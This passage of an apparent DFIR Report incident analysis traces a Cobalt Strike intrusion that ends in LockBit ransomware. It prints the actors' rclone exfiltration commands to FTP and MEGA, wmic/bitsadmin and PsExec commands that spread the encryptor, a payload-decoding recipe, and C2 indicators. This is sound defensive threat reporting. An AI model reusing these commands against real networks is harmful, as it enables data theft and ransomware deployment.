https://thedfirreport.com/wp-content/uploads/2025/01/27138_029-300x75.png 300w" sizes="auto, (max-width: 458px) 100vw, 458px" style="box-sizing: inherit; height: auto; max-width: 100%; border: 0px; vertical-align: middle; clear: both; display: block; margin-left: auto; margin-right: auto; contain-intrinsic-size: 3000px 1500px;"></a></p><figure class="wp-block-image" style="margin: 0px; box-sizing: inherit; display: block;"></figure><p style="box-sizing: inherit; margin: 0px 0px 1em; padding: 0px;"><a href="https://thedfirreport.com/wp-content/uploads/2025/01/27138_030.png" style="box-sizing: inherit; background-color: transparent; text-decoration: underline; color: rgb(186, 24, 24);"><img loading="lazy" decoding="async" class="aligncenter size-full wp-image-41646" src="https://thedfirreport.com/wp-content/uploads/2025/01/27138_030.png" alt="" width="646" height="62" srcset="https://thedfirreport.com/wp-content/uploads/2025/01/27138_030.png 646w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_030-300x29.png 300w" sizes="auto, (max-width: 646px) 100vw, 646px" style="box-sizing: inherit; height: auto; max-width: 100%; border: 0px; vertical-align: middle; clear: both; display: block; margin-left: auto; margin-right: auto; contain-intrinsic-size: 3000px 1500px;"></a></p><p style="box-sizing: inherit; margin: 0px 0px 1em; padding: 0px;">Remote Host:</p><p style="box-sizing: inherit; margin: 0px 0px 1em; padding: 0px;"><a href="https://thedfirreport.com/wp-content/uploads/2025/01/27138_031.png" style="box-sizing: inherit; background-color: transparent; text-decoration: underline; color: rgb(186, 24, 24);"><img loading="lazy" decoding="async" class="aligncenter size-full wp-image-41645" src="https://thedfirreport.com/wp-content/uploads/2025/01/27138_031.png" alt="" width="633" height="353" srcset="https://thedfirreport.com/wp-content/uploads/2025/01/27138_031.png 633w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_031-300x167.png 300w" sizes="auto, (max-width: 633px) 100vw, 633px" style="box-sizing: inherit; height: auto; max-width: 100%; border: 0px; vertical-align: middle; clear: both; display: block; margin-left: auto; margin-right: auto; contain-intrinsic-size: 3000px 1500px;"></a></p><p style="box-sizing: inherit; margin: 0px 0px 1em; padding: 0px;"><strong style="box-sizing: inherit; font-weight: bold;">WMI</strong></p><p style="box-sizing: inherit; margin: 0px 0px 1em; padding: 0px;">The threat actors used the /node option to run a remote command on a backup server and later during ransomware deployment, this is covered further in the<span> </span><a href="https://thedfirreport.com/2025/01/27/cobalt-strike-and-a-pair-of-socks-lead-to-lockbit-ransomware/#defense-evasion" style="box-sizing: inherit; background-color: transparent; text-decoration: underline; color: rgb(186, 24, 24);">Defense Evasion</a><span> </span>and<span> </span><a href="https://thedfirreport.com/2025/01/27/cobalt-strike-and-a-pair-of-socks-lead-to-lockbit-ransomware/#impact" style="box-sizing: inherit; background-color: transparent; text-decoration: underline; color: rgb(186, 24, 24);">Impact</a><span> </span>sections.</p><p style="box-sizing: inherit; margin: 0px 0px 1em; padding: 0px;"><a href="https://thedfirreport.com/wp-content/uploads/2025/01/27138_032.png" style="box-sizing: inherit; background-color: transparent; text-decoration: underline; color: rgb(186, 24, 24);"><img loading="lazy" decoding="async" class="aligncenter size-full wp-image-41644" src="https://thedfirreport.com/wp-content/uploads/2025/01/27138_032.png" alt="" width="1470" height="145" srcset="https://thedfirreport.com/wp-content/uploads/2025/01/27138_032.png 1470w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_032-300x30.png 300w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_032-1024x101.png 1024w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_032-768x76.png 768w" sizes="auto, (max-width: 1470px) 100vw, 1470px" style="box-sizing: inherit; height: auto; max-width: 100%; border: 0px; vertical-align: middle; clear: both; display: block; margin-left: auto; margin-right: auto; contain-intrinsic-size: 3000px 1500px;"></a></p><p style="box-sizing: inherit; margin: 0px 0px 1em; padding: 0px;"><strong style="box-sizing: inherit; font-weight: bold;">Psexec</strong></p><p style="box-sizing: inherit; margin: 0px 0px 1em; padding: 0px;">Systinternal’s Psexec was used by the threat actor for remote execution activity related to the ransomware deployment, referred to in the<span> </span><a href="https://thedfirreport.com/2025/01/27/cobalt-strike-and-a-pair-of-socks-lead-to-lockbit-ransomware/#impact" style="box-sizing: inherit; background-color: transparent; text-decoration: underline; color: rgb(186, 24, 24);">Impact</a><span> </span>section.</p><p style="box-sizing: inherit; margin: 0px 0px 1em; padding: 0px;"><strong style="box-sizing: inherit; font-weight: bold;">Remote Service/SMB</strong></p><p style="box-sizing: inherit; margin: 0px 0px 1em; padding: 0px;">The threat actors repeatedly leveraged remote services to facilitate lateral movement within the network. Their activity began with the deployment of SystemBC and GhostSOCKS proxy tools to a domain controller.</p><p style="box-sizing: inherit; margin: 0px 0px 1em; padding: 0px;">The following data illustrates SMB network activity used to transfer the proxy tools to the domain controller:</p><p style="box-sizing: inherit; margin: 0px 0px 1em; padding: 0px;"><a href="https://thedfirreport.com/wp-content/uploads/2025/01/27138_033.png" style="box-sizing: inherit; background-color: transparent; text-decoration: underline; color: rgb(186, 24, 24);"><img loading="lazy" decoding="async" class="aligncenter size-full wp-image-41643" src="https://thedfirreport.com/wp-content/uploads/2025/01/27138_033.png" alt="" width="1651" height="176" srcset="https://thedfirreport.com/wp-content/uploads/2025/01/27138_033.png 1651w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_033-300x32.png 300w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_033-1024x109.png 1024w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_033-768x82.png 768w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_033-1536x164.png 1536w" sizes="auto, (max-width: 1651px) 100vw, 1651px" style="box-sizing: inherit; height: auto; max-width: 100%; border: 0px; vertical-align: middle; clear: both; display: block; margin-left: auto; margin-right: auto; contain-intrinsic-size: 3000px 1500px;"></a></p><p style="box-sizing: inherit; margin: 0px 0px 1em; padding: 0px;">Remote service creation:</p><p style="box-sizing: inherit; margin: 0px 0px 1em; padding: 0px;"><a href="https://thedfirreport.com/wp-content/uploads/2025/01/27138_034.png" style="box-sizing: inherit; background-color: transparent; text-decoration: underline; color: rgb(186, 24, 24);"><img loading="lazy" decoding="async" class="aligncenter size-full wp-image-41642" src="https://thedfirreport.com/wp-content/uploads/2025/01/27138_034.png" alt="" width="1214" height="200" srcset="https://thedfirreport.com/wp-content/uploads/2025/01/27138_034.png 1214w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_034-300x49.png 300w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_034-1024x169.png 1024w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_034-768x127.png 768w" sizes="auto, (max-width: 1214px) 100vw, 1214px" style="box-sizing: inherit; height: auto; max-width: 100%; border: 0px; vertical-align: middle; clear: both; display: block; margin-left: auto; margin-right: auto; contain-intrinsic-size: 3000px 1500px;"></a></p><p style="box-sizing: inherit; margin: 0px 0px 1em; padding: 0px;">This kind of remote service creation can also be identified over the network with IDS detections such as ET RPC DCERPC SVCCTL – Remote Service Control Manager Access.</p><p style="box-sizing: inherit; margin: 0px 0px 1em; padding: 0px;"><a href="https://thedfirreport.com/wp-content/uploads/2025/01/27138_035.png" style="box-sizing: inherit; background-color: transparent; text-decoration: underline; color: rgb(186, 24, 24);"><img loading="lazy" decoding="async" class="aligncenter size-full wp-image-41641" src="https://thedfirreport.com/wp-content/uploads/2025/01/27138_035.png" alt="" width="1267" height="185" srcset="https://thedfirreport.com/wp-content/uploads/2025/01/27138_035.png 1267w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_035-300x44.png 300w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_035-1024x150.png 1024w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_035-768x112.png 768w" sizes="auto, (max-width: 1267px) 100vw, 1267px" style="box-sizing: inherit; height: auto; max-width: 100%; border: 0px; vertical-align: middle; clear: both; display: block; margin-left: auto; margin-right: auto; contain-intrinsic-size: 3000px 1500px;"></a></p><p style="box-sizing: inherit; margin: 0px 0px 1em; padding: 0px;">Later they used the jump psexec_psh feature of Cobalt Strike to execute PowerShell beacons on a file share server and backup server via remote services.</p><p style="box-sizing: inherit; margin: 0px 0px 1em; padding: 0px;"><a href="https://thedfirreport.com/wp-content/uploads/2025/01/27138_036.png" style="box-sizing: inherit; background-color: transparent; text-decoration: underline; color: rgb(186, 24, 24);"><img loading="lazy" decoding="async" class="aligncenter size-full wp-image-41640" src="https://thedfirreport.com/wp-content/uploads/2025/01/27138_036.png" alt="" width="1454" height="407" srcset="https://thedfirreport.com/wp-content/uploads/2025/01/27138_036.png 1454w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_036-300x84.png 300w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_036-1024x287.png 1024w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_036-768x215.png 768w" sizes="auto, (max-width: 1454px) 100vw, 1454px" style="box-sizing: inherit; height: auto; max-width: 100%; border: 0px; vertical-align: middle; clear: both; display: block; margin-left: auto; margin-right: auto; contain-intrinsic-size: 3000px 1500px;"></a></p><p style="box-sizing: inherit; margin: 0px 0px 1em; padding: 0px;">After initial Base64 decoding, we found the payload used the default Cobalt Strike XOR value of 35.</p><p style="box-sizing: inherit; margin: 0px 0px 1em; padding: 0px;"><a href="https://thedfirreport.com/wp-content/uploads/2025/01/27138_037.png" style="box-sizing: inherit; background-color: transparent; text-decoration: underline; color: rgb(186, 24, 24);"><img loading="lazy" decoding="async" class="aligncenter size-full wp-image-41639" src="https://thedfirreport.com/wp-content/uploads/2025/01/27138_037.png" alt="" width="4030" height="2510" srcset="https://thedfirreport.com/wp-content/uploads/2025/01/27138_037.png 4030w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_037-300x187.png 300w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_037-1024x638.png 1024w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_037-768x478.png 768w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_037-1536x957.png 1536w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_037-2048x1276.png 2048w" sizes="auto, (max-width: 4030px) 100vw, 4030px" style="box-sizing: inherit; height: auto; max-width: 100%; border: 0px; vertical-align: middle; clear: both; display: block; margin-left: auto; margin-right: auto; contain-intrinsic-size: 3000px 1500px;"></a></p><p style="box-sizing: inherit; margin: 0px 0px 1em; padding: 0px;">After decoding the second layer of obfuscation using the XOR key 35, we have the next layer of base64 strings. We can use the XOR key 35 to decode this again. As our next step, we can use the cyber chef recipe below.</p><pre class="wp-block-preformatted" style="box-sizing: border-box; overflow: auto; font-family: &quot;Courier 10 Pitch&quot;, Courier, monospace; font-size: 0.9375rem; background: rgb(238, 238, 238); line-height: 1.6; margin-bottom: 1.6em; max-width: 100%; padding: 1.6em; white-space: pre-wrap;">Regular_expression('User defined','[a-zA-Z0-9+/=]{30,}',true,true,false,false,false,false,'List matches')
From_Base64('A-Za-z0-9+/=',true)
Gunzip()
Label('Decode')
Regular_expression('User defined','[a-zA-Z0-9+/=]{30,}',true,true,false,false,false,false,'List matches')
Conditional_Jump('',false,'',10)
From_Base64('A-Za-z0-9+/=',true)
XOR({'option':'Decimal','string':'35'},'Standard',false)
</pre><p style="box-sizing: inherit; margin: 0px 0px 1em; padding: 0px;">The PowerShell is base64 encoded. Decoding the PowerShell shows that the SMB pipe is named:</p><pre class="wp-block-preformatted" style="box-sizing: border-box; overflow: auto; font-family: &quot;Courier 10 Pitch&quot;, Courier, monospace; font-size: 0.9375rem; background: rgb(238, 238, 238); line-height: 1.6; margin-bottom: 1.6em; max-width: 100%; padding: 1.6em; white-space: pre-wrap;">\\.\pipe\fullduplex_84
</pre><figure class="wp-block-image" style="margin: 0px; box-sizing: inherit; display: block;"></figure><p style="box-sizing: inherit; margin: 0px 0px 1em; padding: 0px;"><a href="https://thedfirreport.com/wp-content/uploads/2025/01/27138_038.png" style="box-sizing: inherit; background-color: transparent; text-decoration: underline; color: rgb(186, 24, 24);"><img loading="lazy" decoding="async" class="aligncenter size-full wp-image-41638" src="https://thedfirreport.com/wp-content/uploads/2025/01/27138_038.png" alt="" width="4030" height="2510" srcset="https://thedfirreport.com/wp-content/uploads/2025/01/27138_038.png 4030w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_038-300x187.png 300w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_038-1024x638.png 1024w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_038-768x478.png 768w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_038-1536x957.png 1536w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_038-2048x1276.png 2048w" sizes="auto, (max-width: 4030px) 100vw, 4030px" style="box-sizing: inherit; height: auto; max-width: 100%; border: 0px; vertical-align: middle; clear: both; display: block; margin-left: auto; margin-right: auto; contain-intrinsic-size: 3000px 1500px;"></a></p><p style="box-sizing: inherit; margin: 0px 0px 1em; padding: 0px;">Upon analyzing the output with Didier Stevens’<span> </span><a href="http://1768.py/" target="_blank" rel="noreferrer noopener" style="box-sizing: inherit; background-color: transparent; text-decoration: underline; color: rgb(186, 24, 24);">1768.py</a><span> </span>script, the findings revealed a match to Cobalt Strike shellcode associated with psexec_psh activity.</p><p style="box-sizing: inherit; margin: 0px 0px 1em; padding: 0px;"><a href="https://thedfirreport.com/wp-content/uploads/2025/01/27138_039.png" style="box-sizing: inherit; background-color: transparent; text-decoration: underline; color: rgb(186, 24, 24);"><img loading="lazy" decoding="async" class="aligncenter size-full wp-image-41637" src="https://thedfirreport.com/wp-content/uploads/2025/01/27138_039.png" alt="" width="643" height="493" srcset="https://thedfirreport.com/wp-content/uploads/2025/01/27138_039.png 643w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_039-300x230.png 300w" sizes="auto, (max-width: 643px) 100vw, 643px" style="box-sizing: inherit; height: auto; max-width: 100%; border: 0px; vertical-align: middle; clear: both; display: block; margin-left: auto; margin-right: auto; contain-intrinsic-size: 3000px 1500px;"></a></p><h2 id="command-and-control" class="wp-block-heading" style="box-sizing: inherit; color: rgb(34, 34, 34); font-family: Heebo, serif; font-weight: 500; line-height: 1.1; margin: 0px 0px 0.75em; font-size: 30px;"><a href="https://thedfirreport.com/2025/01/27/cobalt-strike-and-a-pair-of-socks-lead-to-lockbit-ransomware/#command-and-control" style="box-sizing: inherit; background-color: transparent; text-decoration: underline; color: rgb(34, 34, 34);">Command and Control</a></h2><h4 class="wp-block-heading" style="box-sizing: inherit; color: rgb(34, 34, 34); font-family: Heebo, serif; font-weight: 500; line-height: 1.1; margin: 0px 0px 0.75em; font-size: 20px;">Cobalt Strike (S0154)</h4><p style="box-sizing: inherit; margin: 0px 0px 1em; padding: 0px;">The initial command and control was a Cobalt Strike beacon to compdatasystems.com triggered by the execution of setup_wm.exe.</p><figure class="wp-block-table" style="margin: 0px; box-sizing: inherit; display: block; overflow-x: auto;">
IP | Port | Domain | Ja3 | Ja3s
-- | -- | -- | -- | --
31.172.83.162 | 443 | compdatasystems[.]com | a0e9f5d64349fb13191bc781f81f42e1 | 8ed408107f89c53261bf74e58517bc76
31.172.83.162 | 443 | user.compdatasystems[.]com | a0e9f5d64349fb13191bc781f81f42e1 | 8ed408107f89c53261bf74e58517bc76
159.100.14.254 | 443 | retailadvertisingservices[.]com | a0e9f5d64349fb13191bc781f81f42e1 | 303951d4c50efb2e991652225a6f02b1

</figure><figure class="wp-block-image" style="margin: 0px; box-sizing: inherit; display: block;"></figure><p style="box-sizing: inherit; margin: 0px 0px 1em; padding: 0px;"><a href="https://thedfirreport.com/wp-content/uploads/2025/01/27138_045.png" style="box-sizing: inherit; background-color: transparent; text-decoration: underline; color: rgb(186, 24, 24);"><img loading="lazy" decoding="async" class="aligncenter size-full wp-image-41631" src="https://thedfirreport.com/wp-content/uploads/2025/01/27138_045.png" alt="" width="2538" height="668" srcset="https://thedfirreport.com/wp-content/uploads/2025/01/27138_045.png 2538w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_045-300x79.png 300w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_045-1024x270.png 1024w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_045-768x202.png 768w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_045-1536x404.png 1536w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_045-2048x539.png 2048w" sizes="auto, (max-width: 2538px) 100vw, 2538px" style="box-sizing: inherit; height: auto; max-width: 100%; border: 0px; vertical-align: middle; clear: both; display: block; margin-left: auto; margin-right: auto; contain-intrinsic-size: 3000px 1500px;"></a></p><p style="box-sizing: inherit; margin: 0px 0px 1em; padding: 0px;">Traffic to the GhostSocks server was only observed on the first day.</p><p style="box-sizing: inherit; margin: 0px 0px 1em; padding: 0px;"><a href="https://thedfirreport.com/wp-content/uploads/2025/01/27138_046.png" style="box-sizing: inherit; background-color: transparent; text-decoration: underline; color: rgb(186, 24, 24);"><img loading="lazy" decoding="async" class="aligncenter size-full wp-image-41630" src="https://thedfirreport.com/wp-content/uploads/2025/01/27138_046.png" alt="" width="2541" height="477" srcset="https://thedfirreport.com/wp-content/uploads/2025/01/27138_046.png 2541w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_046-300x56.png 300w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_046-1024x192.png 1024w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_046-768x144.png 768w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_046-1536x288.png 1536w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_046-2048x384.png 2048w" sizes="auto, (max-width: 2541px) 100vw, 2541px" style="box-sizing: inherit; height: auto; max-width: 100%; border: 0px; vertical-align: middle; clear: both; display: block; margin-left: auto; margin-right: auto; contain-intrinsic-size: 3000px 1500px;"></a></p><h2 class="wp-block-heading" id="exfiltration" style="box-sizing: inherit; color: rgb(34, 34, 34); font-family: Heebo, serif; font-weight: 500; line-height: 1.1; margin: 0px 0px 0.75em; font-size: 30px;"><a href="https://thedfirreport.com/2025/01/27/cobalt-strike-and-a-pair-of-socks-lead-to-lockbit-ransomware/#exfiltration" style="box-sizing: inherit; background-color: transparent; text-decoration: underline; color: rgb(34, 34, 34);">Exfiltration</a></h2><p style="box-sizing: inherit; margin: 0px 0px 1em; padding: 0px;">From a file share server the threat actor opened internet explorer and pulled up two sites, qaz[.]im and temp[.]sh.</p><p style="box-sizing: inherit; margin: 0px 0px 1em; padding: 0px;"><a href="https://thedfirreport.com/wp-content/uploads/2025/01/27138_047.png" style="box-sizing: inherit; background-color: transparent; text-decoration: underline; color: rgb(186, 24, 24);"><img loading="lazy" decoding="async" class="aligncenter size-full wp-image-41629" src="https://thedfirreport.com/wp-content/uploads/2025/01/27138_047.png" alt="" width="694" height="483" srcset="https://thedfirreport.com/wp-content/uploads/2025/01/27138_047.png 694w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_047-300x209.png 300w" sizes="auto, (max-width: 694px) 100vw, 694px" style="box-sizing: inherit; height: auto; max-width: 100%; border: 0px; vertical-align: middle; clear: both; display: block; margin-left: auto; margin-right: auto; contain-intrinsic-size: 3000px 1500px;"></a></p><p style="box-sizing: inherit; margin: 0px 0px 1em; padding: 0px;">Both of these sites are known as anonymous temporary file sharing services. They are often used to deploy tools or payloads by threat actors, but in this case we did not observe any downloads. This leads us to assess that they likely used the sites for some small scale data exfiltration.</p><p style="box-sizing: inherit; margin: 0px 0px 1em; padding: 0px;">Around 20 minutes later the threat actor move on to large scale exfiltration using Rclone.</p><p style="box-sizing: inherit; margin: 0px 0px 1em; padding: 0px;"><a href="https://thedfirreport.com/wp-content/uploads/2025/01/27138_048-1.png" style="box-sizing: inherit; background-color: transparent; text-decoration: underline; color: rgb(186, 24, 24);"><img loading="lazy" decoding="async" class="aligncenter size-full wp-image-41732" src="https://thedfirreport.com/wp-content/uploads/2025/01/27138_048-1.png" alt="" width="1465" height="156" srcset="https://thedfirreport.com/wp-content/uploads/2025/01/27138_048-1.png 1465w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_048-1-300x32.png 300w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_048-1-1024x109.png 1024w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_048-1-768x82.png 768w" sizes="auto, (max-width: 1465px) 100vw, 1465px" style="box-sizing: inherit; height: auto; max-width: 100%; border: 0px; vertical-align: middle; clear: both; display: block; margin-left: auto; margin-right: auto; contain-intrinsic-size: 3000px 1500px;"></a></p><p style="box-sizing: inherit; margin: 0px 0px 1em; padding: 0px;"> </p><p style="box-sizing: inherit; margin: 0px 0px 1em; padding: 0px;">Their initial attempt to exfiltrate data with Rclone utilized a FTP configuration targeting a remote server at 93.115.26.127 over port 21. This attempt to exfiltrate data failed because a connection to the remote server could not be established.</p><p style="box-sizing: inherit; margin: 0px 0px 1em; padding: 0px;"><a href="https://thedfirreport.com/wp-content/uploads/2025/01/27138_049.png" style="box-sizing: inherit; background-color: transparent; text-decoration: underline; color: rgb(186, 24, 24);"><img loading="lazy" decoding="async" class="aligncenter size-full wp-image-41627" src="https://thedfirreport.com/wp-content/uploads/2025/01/27138_049.png" alt="" width="1171" height="527" srcset="https://thedfirreport.com/wp-content/uploads/2025/01/27138_049.png 1171w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_049-300x135.png 300w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_049-1024x461.png 1024w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_049-768x346.png 768w" sizes="auto, (max-width: 1171px) 100vw, 1171px" style="box-sizing: inherit; height: auto; max-width: 100%; border: 0px; vertical-align: middle; clear: both; display: block; margin-left: auto; margin-right: auto; contain-intrinsic-size: 3000px 1500px;"></a></p><p style="box-sizing: inherit; margin: 0px 0px 1em; padding: 0px;">The command that was executed was:</p><pre class="wp-block-preformatted" style="box-sizing: border-box; overflow: auto; font-family: &quot;Courier 10 Pitch&quot;, Courier, monospace; font-size: 0.9375rem; background: rgb(238, 238, 238); line-height: 1.6; margin-bottom: 1.6em; max-width: 100%; padding: 1.6em; white-space: pre-wrap;">"%PUBLIC%\Music\rclone.exe" copy E:\REDACTED\customers ftp1:REDACTED/customers -q --ignore-existing --REDACTED-confirm --multi-thread-streams 12 --transfers 12 --no-console
</pre><p style="box-sizing: inherit; margin: 0px 0px 1em; padding: 0px;">Two hours later, the threat actor changed tactics and leveraged Rclone’s MEGA integration to exfiltrate data to<span> </span><a href="https://mega.io/" target="_blank" rel="noreferrer noopener" style="box-sizing: inherit; background-color: transparent; text-decoration: underline; color: rgb(186, 24, 24);">Mega.io</a>. The following command was executed during this second attempt:</p><pre class="wp-block-preformatted" style="box-sizing: border-box; overflow: auto; font-family: &quot;Courier 10 Pitch&quot;, Courier, monospace; font-size: 0.9375rem; background: rgb(238, 238, 238); line-height: 1.6; margin-bottom: 1.6em; max-width: 100%; padding: 1.6em; white-space: pre-wrap;">%WINDIR%\system32\cmd.exe /C .\rclone.exe copy "E:\REDACTED\domain" mega:REDACTED/domain -q --ignore-existing --REDACTED-confirm --multi-thread-streams 12 --transfers 12 --no-console
</pre><p style="box-sizing: inherit; margin: 0px 0px 1em; padding: 0px;">The initial attempt successfully led to data exfiltration to the<span> </span><a href="https://mega.io/" target="_blank" rel="noreferrer noopener" style="box-sizing: inherit; background-color: transparent; text-decoration: underline; color: rgb(186, 24, 24);">Mega.io</a><span> </span>storage service. The following day, the threat actor leveraged a second FTP account and a different server hard-coded into the rclone configuration, achieving another successful exfiltration.</p><p style="box-sizing: inherit; margin: 0px 0px 1em; padding: 0px;"><a href="https://thedfirreport.com/wp-content/uploads/2025/01/27138_050.png" style="box-sizing: inherit; background-color: transparent; text-decoration: underline; color: rgb(186, 24, 24);"><img loading="lazy" decoding="async" class="aligncenter size-full wp-image-41626" src="https://thedfirreport.com/wp-content/uploads/2025/01/27138_050.png" alt="" width="1566" height="782" srcset="https://thedfirreport.com/wp-content/uploads/2025/01/27138_050.png 1566w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_050-300x150.png 300w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_050-1024x511.png 1024w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_050-768x384.png 768w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_050-1536x767.png 1536w" sizes="auto, (max-width: 1566px) 100vw, 1566px" style="box-sizing: inherit; height: auto; max-width: 100%; border: 0px; vertical-align: middle; clear: both; display: block; margin-left: auto; margin-right: auto; contain-intrinsic-size: 3000px 1500px;"></a></p><p style="box-sizing: inherit; margin: 0px 0px 1em; padding: 0px;">Analysis of network logs revealed that several gigabytes of data were exfiltrated over a 16-hour period.</p><h2 id="impact" class="wp-block-heading" style="box-sizing: inherit; color: rgb(34, 34, 34); font-family: Heebo, serif; font-weight: 500; line-height: 1.1; margin: 0px 0px 0.75em; font-size: 30px;"><a href="https://thedfirreport.com/2025/01/27/cobalt-strike-and-a-pair-of-socks-lead-to-lockbit-ransomware/#impact" style="box-sizing: inherit; background-color: transparent; text-decoration: underline; color: rgb(34, 34, 34);">Impact</a></h2><p style="box-sizing: inherit; margin: 0px 0px 1em; padding: 0px;"><a href="https://thedfirreport.com/wp-content/uploads/2025/01/27138_051.png" style="box-sizing: inherit; background-color: transparent; text-decoration: underline; color: rgb(186, 24, 24);"><img loading="lazy" decoding="async" class="aligncenter size-full wp-image-41625" src="https://thedfirreport.com/wp-content/uploads/2025/01/27138_051.png" alt="" width="1818" height="1826" srcset="https://thedfirreport.com/wp-content/uploads/2025/01/27138_051.png 1818w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_051-300x300.png 300w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_051-1020x1024.png 1020w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_051-150x150.png 150w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_051-768x771.png 768w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_051-1529x1536.png 1529w" sizes="auto, (max-width: 1818px) 100vw, 1818px" style="box-sizing: inherit; height: auto; max-width: 100%; border: 0px; vertical-align: middle; clear: both; display: block; margin-left: auto; margin-right: auto; contain-intrinsic-size: 3000px 1500px;"></a></p><p style="box-sizing: inherit; margin: 0px 0px 1em; padding: 0px;">On the eleventh day, the threat actor began a ransomware deployment. This final stage included the preparatory steps to deploy across the network. The process started with the execution of a batch script named SETUP.bat, which created a staging file share:</p><pre class="wp-block-preformatted" style="box-sizing: border-box; overflow: auto; font-family: &quot;Courier 10 Pitch&quot;, Courier, monospace; font-size: 0.9375rem; background: rgb(238, 238, 238); line-height: 1.6; margin-bottom: 1.6em; max-width: 100%; padding: 1.6em; white-space: pre-wrap;">"%WINDIR%\System32\cmd.exe" /C "%PUBLIC%\Music\SETUP.bat"
net session
net share share$=%PUBLIC%\Music /GRANT:Everyone,READ /Y
</pre><p style="box-sizing: inherit; margin: 0px 0px 1em; padding: 0px;">Several files, including the LockBit ransomware encryptor, ds.exe, PSExec, and other helper batch scripts, were uploaded to this shared directory to facilitate the ransomware deployment. These scripts included redundancy for sharing the ransomware binary and executing it.</p><p style="box-sizing: inherit; margin: 0px 0px 1em; padding: 0px;">Next, a script named WMI.bat utilized WMI to copy the ransomware payload from the shared directory (SHARE$) to local machines and execute it. Notably, the threat actor did not limit their targeting to specific hosts but aimed at all accessible hosts within identified subnets. The payload execution command was as follows:</p><pre class="wp-block-preformatted" style="box-sizing: border-box; overflow: auto; font-family: &quot;Courier 10 Pitch&quot;, Courier, monospace; font-size: 0.9375rem; background: rgb(238, 238, 238); line-height: 1.6; margin-bottom: 1.6em; max-width: 100%; padding: 1.6em; white-space: pre-wrap;">%WINDIR%\system32\cmd.exe /c ""%PUBLIC%\Music\WMI.bat" %PUBLIC%\Music\SETUP.bat %PUBLIC%\Music\COPY.bat %PUBLIC%\Music\DEF.bat %PUBLIC%\Music\ds.exe"
</pre><p style="box-sizing: inherit; margin: 0px 0px 1em; padding: 0px;">WMI commands further facilitated payload distribution, leveraging bitsadmin to transfer and execute the ransomware on remote hosts. These commands triggered parent-child process chains, such as wmiprvse.exe spawning from bitsadmin commands:</p><pre class="wp-block-preformatted" style="box-sizing: border-box; overflow: auto; font-family: &quot;Courier 10 Pitch&quot;, Courier, monospace; font-size: 0.9375rem; background: rgb(238, 238, 238); line-height: 1.6; margin-bottom: 1.6em; max-width: 100%; padding: 1.6em; white-space: pre-wrap;">wmic /node:ipv4address,REDACTED,REDACTED,REDACTED,REDACTED /user:"domain.local\Administrator" /password:"REDACTED" process call create "cmd.exe /c bitsadmin /transfer update_service \\REDACTED\share$\ds.exe %APPDATA%\ds.exe&amp;%APPDATA%\ds.exe -pass REDACTED"
</pre><p style="box-sizing: inherit; margin: 0px 0px 1em; padding: 0px;">Additionally, the threat actor employed a batch script named COPY.bat to use PSExec for copying the payload from the shared directory to target machines. Evidence of PSExec executions were identifiable by Service Creation events (Event ID 7045) and execution of PSEXESVC.exe. The relevant commands were:</p><p style="box-sizing: inherit; margin: 0px 0px 1em; padding: 0px;"><strong style="box-sizing: inherit; font-weight: bold;">Source Host executing<span> </span></strong><strong style="box-sizing: inherit; font-weight: bold;">copy.bat</strong><strong style="box-sizing: inherit; font-weight: bold;"><span> </span>and, by extension<span> </span></strong><strong style="box-sizing: inherit; font-weight: bold;">PsExec.exe</strong><strong style="box-sizing: inherit; font-weight: bold;">:</strong></p><pre class="wp-block-preformatted" style="box-sizing: border-box; overflow: auto; font-family: &quot;Courier 10 Pitch&quot;, Courier, monospace; font-size: 0.9375rem; background: rgb(238, 238, 238); line-height: 1.6; margin-bottom: 1.6em; max-width: 100%; padding: 1.6em; white-space: pre-wrap;">PsExec.exe /accepteula @comps1.txt -u "domain.local\Administrator" -p "REDACTED" cmd /c COPY "\\REDACTED\share$\ds.exe" 